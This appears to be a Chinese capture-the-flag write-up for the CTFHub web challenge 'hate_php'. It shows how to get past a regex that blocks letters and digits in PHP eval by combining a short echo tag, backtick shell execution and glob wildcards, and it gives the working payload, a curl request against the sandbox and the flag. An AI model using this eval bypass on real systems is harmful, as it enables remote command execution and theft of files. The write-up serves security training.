---
layout: null
---

### 题目名称：hate_php

题目来源：CTFHub（原题：2021-第五届世界智能大会-[津门杯]国际网络安全创新大赛-Web-hate_php）

题目类别：Web

题目描述：

![hate_php 首页](Ch-ph-wp48-1.jpg)

首页直接高亮了源码，核心就三个点：

- 入口是 eval(code)
- 正则 `[A-Za-z0-9_$@]` 把字母、数字、$、_、@ 全拦了，出现就 die('fighting!')
- 所以只剩符号可用

### 解题思路

入口是 eval(code)，但正则把 A-Z、a-z、0-9、_、$、@ 全部拦了，只要出现就直接 die('fighting!')。

也就是说不能写任何字母数字，不能有变量（$ 和 _ 都禁了），连 @ 也不能用来抑制错误。剩下的只有一堆符号：`< > ? = ! ~ ^ & | * % ( ) [ ] { } / \ . , ; :` 和反引号。

一开始想走取反（~）的老路，比如 (~"phpinfo")()，但用 ?> 做探针发现，只要一进函数调用，后面的东西就不执行了，说明这台是 PHP 5，`("函数名")()` 这种语法是 PHP 7 才有的。

真正能用的两样东西是 PHP 短标签和反引号：

- `<?=` 等价于 `<?php echo`，而它只有 `<` `?` `=` 三个符号，不含字母
- 反引号是 PHP 执行系统命令的运算符，等价于 shell_exec

剩下的问题是命令本身也得写成不含字母数字的形式。Linux 的 shell 通配符正好能解决：`?` 匹配任意一个字符，所以 `/bin/cat` 可以写成 `/???/???`，`/flag` 可以写成 `/????`。

### 详细步骤

1. 先确认过滤

    ```
    ?code=abcdef
    ```

    返回 fighting!，说明字母被拦。

2. 用 ?> 和 <?= 拼一个能执行的短标签

    ```
    ?code=?><?=`/???/??? /????`?>
    ```

    展开后等价于：

    ```php
    <?php echo `/bin/cat /flag`; ?>
    ```

3. 读回显

    响应是一大坨二进制，开头是 ELF 头 7F 45 4C 46，说明 /flag 不是文本文件，而是一个编译好的程序，flag 以字符串形式编在里面。

    另外 /???/??? 其实会匹配到 /bin 下所有三字符的程序（cat、dd、ed、ip、ls、rm、sh、yes 之类），所以 cat 会把它们一起打出来，响应才有一两 MB。

4. 把二进制存下来再抠 flag

    ```
    curl.exe -s -o "D:\work\DS work\_tmp\flag.bin" "http://challenge-cc98e6e63239141a.sandbox.ctfhub.com:10800/?code=%3F%3E%3C%3F%3D%60%2F%3F%3F%3F%2F%3F%3F%3F%20%2F%3F%3F%3F%3F%60%3F%3E"
    ```

    PowerShell 里把它按 Latin-1 读出来，再正则抓 flag：

    ```powershell
    $t = [Text.Encoding]::GetEncoding(28591).GetString([IO.File]::ReadAllBytes("D:\work\DS work\_tmp\flag.bin"))
    [regex]::Matches($t, 'ctfhub\{[^}]*\}') | ForEach-Object { $_.Value }
    ```

    ![拿到 flag](Ch-ph-wp48-2.jpg)

    存下来的二进制在附件里：[flag.bin](Ch-file-wp48-flag.bin)

    输出 ctfhub{c07b83d82d00e905c52e1081}，获得flag

### Payload

```
?code=?><?=`/???/??? /????`?>
```

### flag

ctfhub{c07b83d82d00e905c52e1081}

### 总结&反思
